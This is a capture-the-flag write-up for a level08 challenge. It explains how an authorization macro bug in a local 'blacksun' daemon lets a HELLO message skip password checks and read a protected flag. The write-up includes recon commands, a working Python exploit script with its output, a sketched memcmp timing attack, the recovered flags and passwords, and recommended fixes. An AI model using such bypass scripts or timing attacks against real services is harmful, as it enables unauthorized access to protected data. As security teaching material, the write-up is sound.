Password to log in : fiumuikeil8rung8ahcuiperb   (the level07 flag)
Target : read /home/flag08/.flag, which only flag08 can read.

Summary : a background daemon (blacksun) running as flag08 serves a binary
protocol over a Unix socket with states INIT -> AUTH -> ADMIN. The ADMIN
command reads and returns the flag. A logic bug in the authorization check
(CHECK_STATE macro) lets us reach ADMIN with only a HELLO - no password. The
password itself is also leakable via a memcmp timing attack (slower, shown as
an alternative at the end).


1. Recon - find the service, not a file
----------------------------------------
id ; groups
    --> member of group "blacksun" -> hint there is a blacksun service.
find / -user flag08 2>/dev/null
find / -group blacksun 2>/dev/null | grep -v '^/proc'
ps aux | grep -i blacksun
ls -la /opt/snowcrash/level08/
    --> running process owned by flag08: /opt/snowcrash/level08/blacksun
    --> Unix socket: /run/blacksun/blacksun.sock
    --> readable source (group level08): /opt/snowcrash/level08/blacksun.c
Idea: the daemon runs as flag08, so IT can read the flag. We cannot read the
flag directly, but if we make the daemon do it for us, we win (confused deputy).


2. The key is not directly readable
------------------------------------
ls -la /etc/blacksun/
cat /etc/blacksun/auth.key
    --> Permission denied. The auth key is flag08-only; we must beat the
        protocol, not read the secret.


3. Read the source and learn the protocol
------------------------------------------
cat /opt/snowcrash/level08/blacksun.c

Key facts (with line numbers in blacksun.c):

  States (lines 38-42):   STATE_INIT=0, STATE_AUTH=1, STATE_ADMIN=2
  Commands (lines 45-48): CMD_HELLO=0, CMD_AUTH=1, CMD_ADMIN=2, CMD_QUIT=3

  8-byte header (union, lines 51-60):
      byte0 bitfields: version:3 (bits 0-2), state:2 (bits 3-4), cmd:3 (bits 5-7)
      length   : uint32, little-endian
      checksum : uint16, little-endian
    NOTE: the server reads version (189), length (194), cmd (195) and checksum
    (209) from the header, but NEVER reads the header's `state` field. It tracks
    state itself in ctx.state. So the state we put in the header is ignored.

  Checksum (compute_checksum, lines 90-97): acc ^= byte ^ (index & 0xFF), 16-bit.
    We must replicate this or messages with a payload are rejected (line 211).

  Per-message loop (handle_connection, line 183):
      185  read 8-byte header
      189  reject unless version == 1
      198  reject if payload length > 4096
      204  read payload
      208  verify checksum ONLY when payload length > 0   <-- empty payload = no checksum
      then dispatch on cmd.

  Commands:
      HELLO (222-240): only from STATE_INIT (223); payload must be magic 0xDEAD
                       (233); on success -> ctx.state = STATE_AUTH (237).
      AUTH  (242-258): needs CHECK_STATE(STATE_AUTH) (243); payload == 32 bytes
                       (247); memcmp(payload, g_auth_key, 32) == 0 (251) ->
                       ctx.state = STATE_ADMIN (252).
      ADMIN (260-274): needs CHECK_STATE(STATE_ADMIN) (261); reads the flag
                       (read_flag, 151-167 -> open("/home/flag08/.flag")) and
                       returns "ACCESS GRANTED\nFLAG=...\n" (272).


4. The bug - the ADMIN authorization check (CHECK_STATE macro)
--------------------------------------------------------------
The macro (lines 84-87):

    #define CHECK_STATE(ctx, required)            \
        ( ((required) == STATE_ADMIN)             \
            ? ((ctx)->state >= STATE_AUTH)        \
            : ((ctx)->state == (required)) )

ADMIN calls it on line 261 as CHECK_STATE(&ctx, STATE_ADMIN). Expanding by hand:

    ( (STATE_ADMIN == STATE_ADMIN)      // always true
        ? (ctx.state >= STATE_AUTH)     // <-- this branch is taken
        : (ctx.state == STATE_ADMIN) )

So the ADMIN gate is really:  ctx.state >= STATE_AUTH   ->   ctx.state >= 1

It should have been ctx.state == STATE_ADMIN (exactly 2). Instead it accepts
AUTH(1) OR ADMIN(2). And HELLO alone sets ctx.state = STATE_AUTH (line 237),
before any password.

Chain it:
  - HELLO (magic 0xDEAD)      -> line 237: ctx.state = STATE_AUTH (1)
  - ADMIN                      -> line 261 -> line 86: 1 >= 1 -> TRUE -> flag read
So HELLO -> ADMIN returns the flag with NO CMD_AUTH and NO password. The
memcmp on line 251 never runs.

Why we can't skip HELLO: the server ignores the header's state field and starts
ctx.state at STATE_INIT (line 174). Sending ADMIN first gives 0 >= 1 -> false ->
"access denied" (262). Only HELLO can raise the server's own ctx.state (237).


5. Exploit - HELLO -> ADMIN bypass (the Python script we used)
--------------------------------------------------------------
cat > /tmp/blacksun_bypass.py << 'PYEOF'
#!/usr/bin/env python3
# blacksun level08 - auth bypass via broken CHECK_STATE (HELLO -> ADMIN)
import socket, struct

SOCK      = '/run/blacksun/blacksun.sock'
VER       = 1        # PROTOCOL_VER - server rejects anything else (line 189)
CMD_HELLO = 0
CMD_ADMIN = 2
MAGIC     = 0xDEAD   # MAGIC_HELLO

def make_header(cmd, length, checksum, state=0, version=VER):
    # byte0 packs version(bits 0-2), state(bits 3-4), cmd(bits 5-7) - matches the C union.
    # The server never reads the header's `state`, so we leave it 0.
    byte0 = (version & 0x7) | ((state & 0x3) << 3) | ((cmd & 0x7) << 5)
    return (struct.pack('<B', byte0)       # version/state/cmd
          + struct.pack('<I', length)      # payload length  (uint32, little-endian)
          + struct.pack('<H', checksum)    # XOR-16 checksum (uint16, little-endian)
          + b'\x00')                       # padding -> 8-byte header

def xor16(data):
    # mirror of compute_checksum(): acc ^= byte ^ (index & 0xFF), kept to 16 bits
    acc = 0
    for i, b in enumerate(data):
        acc ^= b ^ (i & 0xFF)
    return acc & 0xFFFF

s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect(SOCK)

# 1) HELLO with magic 0xDEAD -> server runs line 237: ctx.state = STATE_AUTH (no password)
payload = struct.pack('<H', MAGIC)
s.sendall(make_header(CMD_HELLO, len(payload), xor16(payload)) + payload)
print("HELLO:", s.recv(1024))              # expect: HELLO OK

# 2) ADMIN with empty payload -> checksum skipped (plen==0, line 208);
#    broken gate (line 86) accepts state >= STATE_AUTH -> flag returned
s.sendall(make_header(CMD_ADMIN, 0, 0))
print("ADMIN:", s.recv(1024))              # expect: ACCESS GRANTED  FLAG=...

s.close()
PYEOF

python3 /tmp/blacksun_bypass.py
    --> HELLO: b'HELLO OK\n'
    --> ADMIN: b'ACCESS GRANTED\nFLAG=s5cAhoAfNT9GrgqykhZavyBg9\n'

Why it works (tied to the source):
  - version=1 in every header (else rejected at line 189).
  - ADMIN uses length 0, so line 208 ('if plen > 0') skips the checksum check,
    which is why checksum=0 is accepted there.
  - HELLO is required first: it is the only thing that raises ctx.state to
    STATE_AUTH (237), which the broken ADMIN gate (86) then accepts.


6. Alternative path - memcmp timing attack (not needed, but valid)
------------------------------------------------------------------
If the gate had been correct (== STATE_ADMIN), we would have to defeat the
password on line 251:

    if (memcmp(payload, g_auth_key, AUTH_PASS_LEN) == 0) { ... }

memcmp returns at the FIRST differing byte, so its runtime grows with the
number of correct leading bytes. On a local Unix socket (very stable latency)
this timing is measurable. Recover the 32-byte key one position at a time:
for each position, try every candidate character (prefix fixed, rest padded),
time the AUTH response ~20x, take the median; the candidate that takes the
LONGEST is correct (memcmp advanced one byte further). That is 32 x charset
tries instead of charset^32 brute force. Then HELLO -> AUTH(key) -> ADMIN.
(The reference run recovered b'3aaazaaah7g9g5kbt16jpofhnxxcc0yc'.)

This path is slower and noisier; the HELLO->ADMIN bypass above is the clean
solution because the authorization check itself is broken.


The vulnerability
-----------------
Two issues, the first decisive:

1. Broken access control (lines 84-87, gate at 261, enabled by 237):
   CHECK_STATE grants ADMIN to any session with state >= STATE_AUTH instead of
   == STATE_ADMIN, and a pre-auth state is misleadingly named STATE_AUTH ("may
   attempt a password"), not "authenticated". HELLO promotes to STATE_AUTH with
   no password, so the whole AUTH step is skippable.
   Fix: require an exact state (ctx->state == STATE_ADMIN), and name states so
   "ready to authenticate" is never confused with "authenticated".

2. Non-constant-time comparison (line 251):
   memcmp leaks timing and allows byte-by-byte key recovery.
   Fix: use a constant-time comparison (e.g. CRYPTO_memcmp / timingsafe_bcmp)
   for any secret (passwords, tokens, keys, signatures).

Lesson: before attacking the secret, check whether the authorization LOGIC is
sound. Here the state check was wrong, so the hard crypto-style timing attack
was unnecessary.

Flag : s5cAhoAfNT9GrgqykhZavyBg9   (becomes the level09 password)